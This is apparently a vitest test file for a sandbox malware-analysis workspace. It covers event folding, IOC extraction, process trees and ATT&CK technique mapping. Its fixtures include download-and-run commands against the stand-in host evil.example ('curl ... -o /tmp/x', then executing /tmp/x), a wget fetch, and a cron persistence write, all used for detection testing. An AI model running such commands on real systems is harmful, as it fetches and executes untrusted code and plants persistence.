import { describe, expect, it } from 'vitest'
import { applyEvents, emptyWorkspace, fileTechniques, important, indicatorsOf, iocsOf, processTree, sliceStream, statusPill, techniquesOf, timeshift } from './liveWorkspace'

const hello = { k: 'hello', run: 'run_ab', route: 'linux-sandbox', job: 'j', published_at: 1000, ends_by: 1300, interactive: true, control_mode: 'hybrid', guest_net: '192.0.2.10', sources: { network: { live: true }, processes: { live: true } } }

describe('the live workspace model', () => {
  it('folds connections, DNS, HTTP and its response, processes and files', () => {
    const s = applyEvents(emptyWorkspace(), [
      hello,
      { k: 'conn', conn: 'tcp-1', proto: 'tcp', client: '192.0.2.10:4000', server: '203.0.113.5:80', server_ip: '203.0.113.5', server_port: 80, first: 1001 },
      { k: 'dns', t: 1001, qname: 'evil.example', qtype: 'A', response: false, answers: [] },
      { k: 'http', id: 'tcp-1#1', conn: 'tcp-1', t: 1002, method: 'POST', url: 'http://evil.example/x', host: 'evil.example', req_headers: [['Host', 'evil.example']], req_body_offset: 60, req_body_len: 5 },
      { k: 'http_response', id: 'tcp-1#1', status: 200, resp_headers: [['Content-Type', 'application/octet-stream']], content_type: 'application/octet-stream' },
      { k: 'proc', pid: 10, ppid: 1, name: 'sh', cmd: 'sh -c curl http://evil.example/x -o /tmp/x', t: 1003 },
      { k: 'proc', pid: 11, ppid: 10, name: 'x', cmd: '/tmp/x', exe: '/tmp/x', t: 1004 },
      { k: 'proc_exit', pid: 11, t: 1005 },
      { k: 'file', op: 'write', path: '/tmp/x', size: 10, sha256: 'a'.repeat(64), magic: 'elf', t: 1003 },
      { k: 'control', control_mode: 'hybrid', controllable: true, mode: 'automation', started: 1000, ends_by: 1300, cap_ends_by: 1600 },
    ])
    expect(s.connOrder).toEqual(['tcp-1'])
    expect(s.http['tcp-1#1']?.status).toBe(200)
    expect(important.http(s.http['tcp-1#1']!, [])).toBe(true)
    expect(processTree(s).map((n) => [n.proc.pid, n.depth])).toEqual([[10, 0], [11, 1]])
    expect(s.procs[11]?.exited).toBe(1005)
    expect(statusPill(s).label).toBe('Automated')
    const iocs = iocsOf(s)
    expect(iocs.map((i) => `${i.kind}:${i.value}`)).toEqual(expect.arrayContaining(['domain:evil.example', 'ip:203.0.113.5', 'url:http://evil.example/x', `sha256:${'a'.repeat(64)}`]))
    expect(iocs.some((i) => i.value === '192.0.2.10')).toBe(false)
  })

  it('starts again on a new hello (a reopened feed replays the run)', () => {
    const once = applyEvents(emptyWorkspace(), [hello, { k: 'dns', qname: 'a.example', t: 1 }])
    const again = applyEvents(once, [hello])
    expect(again.dns).toEqual([])
  })

  it('says who drives', () => {
    const s = applyEvents(emptyWorkspace(), [hello, { k: 'control', controllable: true, mode: 'analyst', started: 1000, ends_by: 2000 }])
    expect(statusPill(s).label).toBe('Interactive: you control this VM')
    expect(statusPill(applyEvents(s, [{ k: 'end', reason: 'run ended' }])).label).toBe('Ended')
  })

  it('derives techniques only from what a process did', () => {
    expect(techniquesOf({ cmd: 'sh -c wget http://x/y' }).map((t) => t.id)).toEqual(['T1059.004', 'T1105'])
    expect(techniquesOf({ cmd: '/usr/bin/sleep 5' })).toEqual([])
    expect(indicatorsOf({ cmd: 'crontab -l', exe: '/usr/bin/crontab' })).toContain('persistence')
    expect(indicatorsOf({ cmd: 'python3 /usr/local/sbin/honeypot-interact --seconds 437 --out /x', exe: '/usr/bin/python3' })).toEqual([])
    expect(fileTechniques([{ id: '1', t: 0, op: 'write', path: '/etc/cron.d/x', size: 1, sha256: '', magic: 'text', process: '' }]).map((t) => t.id)).toEqual(['T1053.003'])
  })

  it('cuts a body out of the stream by offset', () => {
    const b64 = (t: string) => btoa(t)
    const msgs = [{ dir: 'out', offset: 0, data: b64('POST / HTTP/1.1\r\n\r\nAB') }, { dir: 'out', offset: 21, data: b64('CDE') }, { dir: 'in', offset: 0, data: b64('zz') }]
    expect(new TextDecoder().decode(sliceStream(msgs, 'out', 19, 5))).toBe('ABCDE')
  })

  it('shows time from the run start', () => {
    expect(timeshift(1012.34, 1000)).toBe('+12.3 s')
    expect(timeshift('1970-01-01T00:16:50Z', 1000)).toBe('+10.0 s')
  })
})
